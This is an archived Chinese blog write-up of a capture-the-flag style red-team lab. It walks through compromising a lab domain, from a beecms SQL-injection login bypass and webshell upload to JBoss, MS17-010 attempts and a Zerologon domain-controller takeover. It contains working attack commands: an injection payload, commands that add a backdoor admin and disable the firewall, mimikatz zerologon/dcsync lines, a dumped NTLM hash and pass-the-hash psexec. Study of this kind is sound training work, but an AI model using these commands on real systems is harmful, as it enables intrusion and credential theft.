---
title: cyber-lab5
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/cyber-lab5
published_at: '2026-01-13'
archived_at: '2027-01-02'
category: 02-redteam-intranet
tags:
- emo
summary: lab5 精简思路\n1 外网10主机beecms先拿shell，然上传fscan扫到20.30，都可以直接用zerologon域控提权打，但是20扫到jboss，所以20用jboss打，可以jboss全局代理在本地打，也可以上传到10主机打，然后拿到20主机的shell，30主机我是用域控zerologon打的，当然...
license: 版权归原作者所有
content_hash: sha256:db0954f9e56ab7fe893a6c344dee6c3036a862cc5231342a55684b2b8c5a57ba
---

> **原文标题**：cyber-lab5
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/cyber-lab5>
> **发布日期**：2026-01-13 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

# lab5

精简思路

```
外网10主机beecms先拿shell，然上传fscan扫到20.30，都可以直接用zerologon域控提权打，但是20扫到jboss，所以20用jboss打，可以jboss全局代理在本地打，也可以上传到10主机打，然后拿到20主机的shell，30主机我是用域控zerologon打的，当然可以用MS14-068 （CVE-2014-6324）打
```

[cyberstrikelab——lab5,从CMS漏洞到全域沦陷的渗透过程-CSDN博客](https://blog.csdn.net/2301_80217770/article/details/146536478)

## beecms之sql伪造登入+文件上传rce-flag1

fscan扫到10主机，然后去扫端口扫到6582端口

这个愚安2面写过

<https://luo-kaihong.github.io/p/%E6%9F%90%E4%BC%81%E4%B8%9A%E4%BA%8C%E9%9D%A2/#web4-1>

直接登入页面伪造登入

```
user=-1'+uniselecton+selselectect+1,'admin','e10adc3949ba59abbe56e057f20f883e',0,0+%23&password=123456
```

![image-20260113201426385](./images/01.webp)

302了，然后就进入了后台，添加产品，模块这有上传文件的功能，上传一个马就行

![image-20260113201946886](./images/02.webp)

然后蚁剑连拿flag

![image-20260113202135416](./images/03.webp)

## jboss漏洞+zerologon域控提权-flag2&flag3

上传fscan扫一下发现一个20主机存在一个jboss的web站，30主机不知道啥，看别人扫出了永恒之蓝？，但是依旧可以打CVE-2020-1472，由于不想打那个，那就打jboss+永恒之蓝

![image-20260113204412671](./images/04.webp)

先搭建代理

```
sudo openvpn --config cyberstrikelab.com-lab5.ovpn --keepalive 10 60 --route-nopull --route 192.168.10.0 255.255.255.0 &
#这样忽略服务端推送的所有路由配置”。这样它就不会改你的默认网关了。然后手动把需要的那个内网段补回
```

但是后面发现kali竟然不能用jboss，又放本地打

```
windows_x64_admin.exe -l 172.16.233.2:8000 -s 123
win_agent.exe -c 172.16.233.2:8000 -s 123 --reconnect 8
```

然后用jboss工具扫描20主机

![image-20260113220156761](./images/05.webp)

![image-20260113220319098](./images/06.webp)

打完打永恒之蓝呗

```
proxychains4  msfconsole
use auxiliary/admin/smb/ms17_010_command
set RHOSTS 192.168.20.30
set COMMAND type C:\\flag.txt
run
```

没打出来，看网上文章说这个洞是非预期，后面全修了，那又是打zerologon域控提权呗

依旧给10主机添加用户

```
REG ADD HKLM\SYSTEM\CurrentControlSet\Control\Terminal" "Server /v fDenyTSConnections /t REG_DWORD /d 00000000 /f
net user hack Admin@123 /add
net localgroup Administrators hack /add
netsh firewall set opmode disable
```

然后登入

```
xfreerdp /u:hack /p:'Admin@123' /v:192.168.10.10 /cert:ignore /tls-seclevel:0 /drive:share,/mnt/xpw/kali_shard
#/tls-seclevel:0 参数，降低安全验证等级，允许连接旧系统。
```

然后上线cs直接打了

```
shell mimikatz.exe "lsadump::zerologon /target:192.168.20.30 /ntlm /null /account:WIN-7NRTJO59O7N$ /exploit" "exit"
```

```
shell mimikatz.exe "lsadump::dcsync /csv /domain:cyberstrikelab.com /dc:WIN-7NRTJO59O7N.cyberstrikelab.com /user:administrator /authuser:WIN-7NRTJO59O7N$ /authpassword:\"\" /authntlm" "exit"
```

![image-20260113223814835](./images/07.webp)

```
90bc407917c39080424e9119821e200a
```

```
proxychains4 impacket-psexec -hashes :90bc407917c39080424e9119821e200a cyberstrikelab.com/administrator@192.168.20.30
```

![image-20260113223924769](./images/08.webp)
